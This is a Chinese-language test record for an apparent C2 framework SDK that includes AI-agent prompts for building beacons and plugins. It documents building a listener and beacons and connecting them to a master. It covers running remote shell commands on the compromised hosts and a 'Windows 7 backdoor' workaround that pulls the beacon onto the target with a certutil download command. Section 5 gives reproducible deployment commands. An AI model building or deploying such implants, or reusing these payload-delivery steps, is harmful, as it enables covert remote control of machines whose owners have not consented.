# SDK AI 文档体系（AGENTS.md / ai/ / sdkguide）验证记录

- 日期：2026-12-03
- 类型：文档与开发工具（不涉及 RPC 契约、`proto/`、任务内容格式、路由下标与配置项）
- 变更：新增 `sdk/AGENTS.md`、`sdk/ai/`（catalog / menu / prompts / packs / master-contract / workflow / README）、
  `sdk/cmd/sdkguide`，并修正 README 与两份 RPC 规范里的过期数字/已下线条目。
- 目的：让**只有 SDK、没有 master 源码**的第三方开发者（及其 AI agent）能先看到完整可选项目与功能包菜单，
  再按提示词开发出行为上完整适配 master 的节点 / beacon / 插件 / 安装包。

## 1. 本地校验

环境：Windows 11 工作树，Go 1.27.4。

| 项 | 命令 | 结果 |
|---|---|---|
| 构建 | `cd sdk && go build ./...` | 通过 |
| 静态检查 | `go vet`（27 个非 `bof` 包）+ `go vet -unsafeptr=false ./bof/` | 通过（`bof` 的 unsafeptr 为加载器固有形态，按 Makefile 既有口径排除） |
| 单测 | `cd sdk && go test ./...` | 全部通过；新增 `cmd/sdkguide` 测试（目录校验、菜单最新性、提示词 YAML 头、可选方法覆盖） |
| 菜单校验 | `cd sdk && go run ./cmd/sdkguide -check` | `✓ 菜单校验通过：9 个项目、13 个功能包、19 个可选 RPC、10 个行为特征，ai/menu.md 已是最新` |
| 格式化 | `gofmt -l cmd/sdkguide` | 无输出 |

**独立副本验证（模拟第三方只拿到 SDK）**：把 `sdk/` 单独复制到工作树外的空目录（17.9 MB，含 `vendor/`），
在该副本内执行：

```bash
go build -mod=vendor ./...        # 通过
go run ./cmd/sdkguide -check      # 通过（菜单/提示词/方法覆盖一致）
go run ./examples/listener-tcp    # 启动成功，打印 16 位接入密钥
go run ./cmd/workercheck -addr 127.0.0.1:7970 -key <key> -kind listener
```

`workercheck` 结论：**合规（L2）**；`ListHostsPaged` / Builder / 4 个横向方法按预期 `DEGRADED`，
`ConsoleExec` / `HostExec` 为 `PASS`（示例实现）。

## 2. 测试机端到端（SDK 独立构建的节点接入真实 master）

环境：

| 项 | 值 |
|---|---|
| 平台机 | `192.168.178.155`（Ubuntu 26.04.1 LTS，Go 1.27.4 位于 `/opt/go1.27.4`） |
| master | 已部署于 `/opt/xt-final/deploy/master`，监听 `:8080`（本轮未改 master，仅作为黑盒） |
| 第三方模拟 | 仅上传 `sdk/` 目录（tar.gz 5.6 MB，不含 master 源码）到 `/opt/xt-ai-sdk` |

步骤与结果：

| 步骤 | 实测 |
|---|---|
| 构建监听器 | `go build -mod=vendor -o /opt/xt-ai-run/tcp-listener ./examples/listener-tcp`（Go 1.27.4）成功 |
| 构建 beacon / workercheck | 分别构建 Linux beacon 与 Windows beacon（Go 1.27.4）、`cmd/workercheck` 成功 |
| 启动节点 | `/opt/xt-ai-run/tcp-listener --init -c listener.json --set name=sdk-ai-listener --set rpc_listen=127.0.0.1:7980 --set public_addr=192.168.178.155:27920 --set listen=:27920`；终端打印 16 位密钥 `zwZ5ERj79sCEr25a` |
| 契约检查 | `workercheck -addr 127.0.0.1:7980 -key … -kind listener` → **合规（L2）** |
| master 添加 | `POST /api/v1/c2/worker/add {"ip":"127.0.0.1","port":7980,"key":"…"}` → `code=200`，`kind=listener`、`spec=tcp/v1`、`name=sdk-ai-listener` |
| 探活 | `POST /c2/worker/probe` → `节点在线`，`version=1.0.0`，`host_count=0` |
| 台账 meta | `meta_json={"public_addr":"192.168.178.155:27920","protocol":"tcp/v1","features":["console_v1","host_command_v1"],"extra":{…}}` |
| beacon 上线 | SDK 的 `examples/beacon-tcp`（Linux）连接监听器 ingress：`已上线：1d5e3ae7…（caps=file_cred_v1,file_proto_v2）` |
| 主机台账 | `POST /c2/gethostinfo?worker=sdk-ai-listener` 返回该主机：`hostname=dev`、`os_type=linux`、`online=true`、`caps=file_cred_v1,file_proto_v2` |
| 业务调用 | `POST /c2/cmd {"id":"1d5e3ae7…","cmd":"shell echo SDK-E2E-OK; uname -a"}` → `queued=true`、`type=0xA1`、`task_id=task-1` |
| 结果回读 | `POST /c2/gettasklog` → `result="SDK-E2E-OK\nLinux dev 7.0.0-43-generic …"` |

结论：**只用 SDK 源码构建的监听器 + beacon，在未改动的 master 上完成「添加 → 探活 → 主机上线 → 下发指令 → 结果回读」全链路**。

## 3. Windows 7 后门复验（工具链限制与可行路径）

环境：`192.168.178.162`（Windows 7 `dev-PC`，Go 未安装；用 `certutil -urlcache` 从测试机 8898 端口下载载荷）。

- 用 SDK 的 Go 1.27.4 构建的 Windows beacon 在 Win7 上**启动即退出、无日志**；原因是 Go 1.21 起
  `windows/amd64` 最低要求 Windows 10（SDK 模块 `go.mod` 要求 Go 1.27）。
- 可行路径（已实测）：把 `sdk/beaconsdk`（纯标准库、零第三方依赖）复制进 `go 1.20` 模块，
  以 `examples/beacon-tcp/main.go` 为控制循环，用 Go 1.20.5 交叉编译 `windows/amd64`。
- 实测结果：

| 步骤 | 实测 |
|---|---|
| 构建 | `GOOS=windows GOARCH=amd64 go1.20.5 build` → `PE32+ executable for MS Windows 6.01`，5.18 MB |
| 下载 | Win7 `certutil -urlcache -split -f http://192.168.178.155:8898/beacon-win7.exe` 成功 |
| 上线 | listener 台账新增 `8ab0f498… | dev-PC | windows | online=true | caps=file_cred_v1,file_proto_v2` |
| 业务调用 | `/c2/cmd` → `shell echo WIN7-SDK-E2E && hostname && ver` → `queued=true`、`type=0xA1` |
| 结果回读 | `result="WIN7-SDK-E2E \r\ndev-PC\r\n\r\nMicrosoft Windows [版本 6.1.7600]\r\n"` |

该限制与 workaround 已写入 `sdk/ai/prompts/beacon.md` §5 与 `sdk/ai/workflow.md` §8，避免第三方把
「Win10 上验证通过」误当成「Win7 可用」。

## 4. 发现与说明

1. **Win7/2012 是工具链限制，不是 SDK 契约限制**：节点侧（Linux）与协议契约不受影响；Go beacon 需旧工具链或非 Go 实现。
2. **示例监听器自带演示主机**：`examples/listener-tcp` 预置 `tcp-host-1`（`demo-tcp`）用于演示，
   真实 beacon 上线后会出现独立主机记录；验证时以真实 beacon id 为准。
3. **菜单完整性由工具守护**：`sdkguide -check` 会把 `spec/rpc-manifest.json` 的 19 个可选方法与
   `workersdk` 的 10 个 Feature 常量逐项对照菜单覆盖；新增可选方法/特征若没进菜单会直接失败。
4. **文档不再手写方法总数**：`README` 的 58 / 19 与 `rpc-manifest.json` 一致；catalog 中的固定服务方法数由 `-check` 校验。
5. 本轮验证未修改 master 源码或二进制；master 仅作为已部署黑盒使用。测试完成后已移除测试节点 `sdk-ai-listener`、
   停止测试进程，并清理 Win7 临时载荷。

## 5. 可复现命令（测试机）

```bash
# 上传 SDK 后（/opt/xt-ai-sdk），构建 SDK 示例
cd /opt/xt-ai-sdk
/opt/go1.27.4/bin/go build -mod=vendor -o /opt/xt-ai-run/tcp-listener ./examples/listener-tcp
/opt/go1.27.4/bin/go build -mod=vendor -o /opt/xt-ai-run/workercheck ./cmd/workercheck

# 启动节点（--init 生成配置与 key.txt）
cd /opt/xt-ai-run
./tcp-listener --init -c listener.json \
  --set name=sdk-ai-listener --set rpc_listen=127.0.0.1:7980 \
  --set public_addr=192.168.178.155:27920 --set listen=:27920
XT_EXAMPLE_INGRESS=0.0.0.0:27920 ./tcp-listener -c listener.json &

# 契约检查
./workercheck -addr 127.0.0.1:7980 -key "$(cat key.txt)" -kind listener

# master 控制台 API（Authorization 直接放登录 token，不是 Bearer）
TOKEN=$(curl -s -X POST http://127.0.0.1:8080/api/v1/login \
  -H 'Content-Type: application/json' -d '{"username":"admin","password":"<初始口令>"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["token"])')
curl -s -X POST http://127.0.0.1:8080/api/v1/c2/worker/add \
  -H 'Content-Type: application/json' -H "Authorization: $TOKEN" \
  -d "{\"ip\":\"127.0.0.1\",\"port\":7980,\"key\":\"$(cat key.txt)\",\"remark\":\"sdk-ai-e2e\"}"
```
